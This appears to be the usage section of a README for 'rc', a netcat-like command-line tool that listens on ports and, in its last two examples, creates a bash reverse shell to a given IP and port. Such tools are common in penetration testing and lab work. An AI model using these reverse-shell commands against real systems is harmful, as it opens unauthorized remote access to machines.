Usage
------------------------
```
rc [options] [destination] [port]
```

Usage Examples
------------------------

Show the help 
```
rc --help
```

Listen to port **55660** on localhost
```
rc -lp 55660
```

Listen to port **55660** on localhost with command history :
```
rc -lpH 55660
```

Listen to port **55660** on localhost udp :
```
rc -lpu 55660
```

Listen to port **55660** on specified ip (192.168.1.10) :
```
rc -l 192.168.1.10 55660
```

Create a bash reverse shell on port **55660** on localhost:
```
rc -rp 55660 bash
```
Create a bash reverse shell on port **55660** on specified ip:
```
rc -r theip 55660 bash
```